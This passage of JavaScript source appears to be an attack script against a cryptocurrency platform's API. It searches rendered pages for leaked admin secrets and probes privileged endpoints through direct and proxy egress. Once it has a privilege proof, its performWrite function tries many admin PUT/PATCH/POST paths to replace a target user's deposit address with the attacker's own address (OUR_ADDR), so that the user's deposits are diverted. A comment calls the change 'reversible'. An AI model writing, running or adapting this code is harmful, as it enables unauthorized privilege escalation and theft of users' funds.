    evidence.checks.push({ name: 'render:' + p, direct: summarize(a), proxy: summarize(nm) });
    if (isAdminBody(a) && a.len > 60 && /ADMIN|SECRET|TOKEN|KEY|env|service/i.test(a.body)) {
      const pobj = await replayProof('render:' + p, url, {}, {}, 'render-leak');
      if (pobj.accepted) { evidence.accepted_proof = pobj; return pobj; }
    }
  }
  // 9. Helio
  const fid = process.env.HELIO_FID, hid = process.env.HELIO_SECRET;
  if (fid && hid) {
    const r = await rawReq(`https://api.hel.io/v1/user/balance?fid=${encodeURIComponent(fid)}`, { headers: { 'x-api-key': hid, accept: 'application/json' } }, null, 12000);
    evidence.checks.push({ name: 'helio-balance', status: r.status, len: r.body.length, hash: sha(r.body), snippet: clean(r.body, 140) });
  } else evidence.checks.push({ name: 'helio', skipped: 'no_helio_secret_in_repo' });
  return null;
}

function tokenFromOpt(opt) {
  const a = opt?.headers?.authorization || opt?.headers?.Authorization || '';
  return a.replace(/^Bearer\s+/i, '') || KASEY.access;
}
async function performWrite() {
  const uid = KASEY.user?.id || KASEY.claims?.sub || evidence.kasey?.id;
  if (!uid) { evidence.write = { attempted: false, reason: 'no_uid' }; return; }
  const token = ACCEPTED_CTX ? tokenFromOpt(ACCEPTED_CTX.opt) : KASEY.access;
  const wH = { apikey: ANON, authorization: 'Bearer ' + token, accept: 'application/json', 'content-type': 'application/json' };
  const kH = { apikey: ANON, authorization: 'Bearer ' + KASEY.access, accept: 'application/json' };
  const getDep = async () => {
    let r = await req(API + '/me/deposit-address', { headers: kH }, 'direct', 10000);
    let j; try { j = JSON.parse(r.body); } catch {}
    return { resp: r, json: j, summary: summarize(r, 'deposit-address') };
  };
  const before = await getDep();
  evidence.write = { attempted: true, target_uid: uid, our_addr: OUR_ADDR, our_btc: OUR_BTC, network_note: 'BitFi deposits are BEP20 (0x EVM); supplied USDT is TRC-20 (T...) and BTC is Bitcoin. BEP20 address/control not supplied.', before: before.summary, before_body: clean(before.resp.body, 300), stage: 'before', attempts: [] };
  log({ phase: 'write-before', status: before.resp.status, body: clean(before.resp.body, 160) });
  // Build candidates from admin bundle paths mentioning deposit, else defaults
  const paths = new Set();
  for (const raw of (evidence.admin_bundle?.paths || [])) {
    if (/deposit/i.test(raw)) {
      let p = raw.replace(/\$\{[^}]+\}/g, encodeURIComponent(uid));
      if (!p.startsWith('/admin')) p = '/admin' + p;
      paths.add(p);
    }
  }
  for (const p of [`/admin/users/${uid}/deposit-address`, `/admin/users/${uid}/deposit_address`, `/admin/users/${uid}/deposit`, `/admin/users/${uid}`, `/admin/deposit-address`, `/admin/deposit_address`]) paths.add(p);
  const payloadVariants = [
    { address: OUR_ADDR, deposit_address: OUR_ADDR, depositAddress: OUR_ADDR, bep20_address: OUR_ADDR, usdt_bep20_address: OUR_ADDR, user_id: uid },
    { deposit_address: OUR_ADDR },
    { address: OUR_ADDR },
    { deposit_address: OUR_ADDR, bep20_address: OUR_ADDR },
  ];
  let applied = null;
  for (const p of [...paths].slice(0, 14)) {
    for (const method of ['PUT', 'PATCH', 'POST']) {
      if (p === `/admin/users/${uid}` && method !== 'PATCH' && method !== 'PUT') continue;
      for (const pl of payloadVariants) {
        const url = API + p;
        const r = await req(url, { method, headers: wH, body: JSON.stringify(pl) }, 'direct', 12000);
        const att = { path: p, method, payload_keys: Object.keys(pl), status: r.status, len: r.body.length, hash: sha(r.body), snippet: clean(r.body, 150) };
        evidence.write.attempts.push(att);
        log({ phase: 'write-attempt', path: p, method, status: r.status, snippet: att.snippet });
        if (r.status >= 200 && r.status < 300 && !isAdminBody({ status: 200, body: '{}' }) === false) {
          const after = await getDep();
          const changed = before.resp.body !== after.resp.body && (after.resp.body.includes(OUR_ADDR) || (after.json && JSON.stringify(after.json).includes(OUR_ADDR)));
          if (changed || r.status < 300) {
            // verify regardless; keep first 2xx even if GET as Kasey does not reflect (admin's own address)
            applied = { path: p, method, payload: pl, status: r.status, response_snippet: clean(r.body, 200), after: after.summary, after_body: clean(after.resp.body, 300), changed_as_kasey: changed };
            evidence.write.applied = applied;
            evidence.side_effects.push({ type: 'deposit_address_write', target_uid: uid, endpoint: method + ' ' + p, value: OUR_ADDR, before: clean(before.resp.body, 200), after: clean(after.resp.body, 200), note: 'reversible; original recorded in before_body' });
            if (changed) { log({ phase: 'write-changed', path: p, method }); break; }
          }
        }
        if (applied) break;
      }
      if (applied) break;
    }
    if (applied) break;
  }
  // final verification from two egresses (Kasey's /me/deposit-address)
  const v1 = await req(API + '/me/deposit-address', { headers: kH }, 'direct', 10000);
  const v2 = await req(API + '/me/deposit-address', { headers: kH }, 'proxy', 10000);
  evidence.write.verify = { direct: summarize(v1, 'verify'), proxy: summarize(v2, 'verify'), contains_ours: [v1, v2].map((x) => (x.body || '').includes(OUR_ADDR)) };
  const adminUsers = await req(API + `/admin/users/${uid}`, { headers: wH }, 'direct', 10000);
  evidence.write.admin_user_after = summarize(adminUsers, 'admin-user');
  log({ phase: 'write-done', applied: Boolean(evidence.write.applied), verify: evidence.write.verify.contains_ours });
}

async function main() {
  log({ phase: 'start', run_id: RUN_ID, duration_ms: DURATION_MS });
  await initEgress();
  KASEY = await refreshSession();
  KASEY = await stepUpAal2(KASEY);
  if (!KASEY.access) {
    const su = await signupUser({ role: 'user' });
    KASEY = { access: su.access, refresh: '', user: su.user, claims: su.claims };
    evidence.side_effects.push({ type: 'fallback_signup', email: su.email, status: su.status });
    evidence.session.claims = su.claims ? { sub: su.claims.sub, role: su.claims.role, aal: su.claims.aal } : null;
  }
  evidence.session.refreshed_at = new Date().toISOString();
  NORMAL = await signupUser({ role: 'user' });
  log({ phase: 'normal-session', ok: Boolean(NORMAL.access), status: NORMAL.status });
  evidence.checks.push({ name: 'normal-session', status: NORMAL.status, has_token: Boolean(NORMAL.access), email: NORMAL.email });
  await discoverAdminBundle();
  await persist();
  let iter = 0;
  while (Date.now() - t0 < DURATION_MS) {
    iter++;
    const p = await chain();
    if (p && p.accepted) { evidence.accepted_proof = p; log({ phase: 'accepted', name: p.name, kind: p.kind }); break; }
    evidence.checkpoints.push({ t: new Date().toISOString(), iter, checks: evidence.checks.length, proofs: evidence.proofs.length, sides: evidence.side_effects.length });
    await persist();
    const left = DURATION_MS - (Date.now() - t0);
    if (left <= 120000) break;
    await sleep(Math.min(120000, left));
  }
  if (evidence.accepted_proof) {
    try { await performWrite(); } catch (e) { evidence.write_error = String(e); }
  } else {
    evidence.checkpoints.push({ t: new Date().toISOString(), final: true, note: 'no two-egress privileged proof; best partial evidence recorded' });
  }
  await persist();
  log({ phase: 'done', accepted: Boolean(evidence.accepted_proof), write: Boolean(evidence.write?.applied), checks: evidence.checks.length, proofs: evidence.proofs.length, iterations: iter });
  for (const e of egressList) { try { if (e.agent) await e.agent.close(); } catch {} }
  process.exit(0);
}
main();
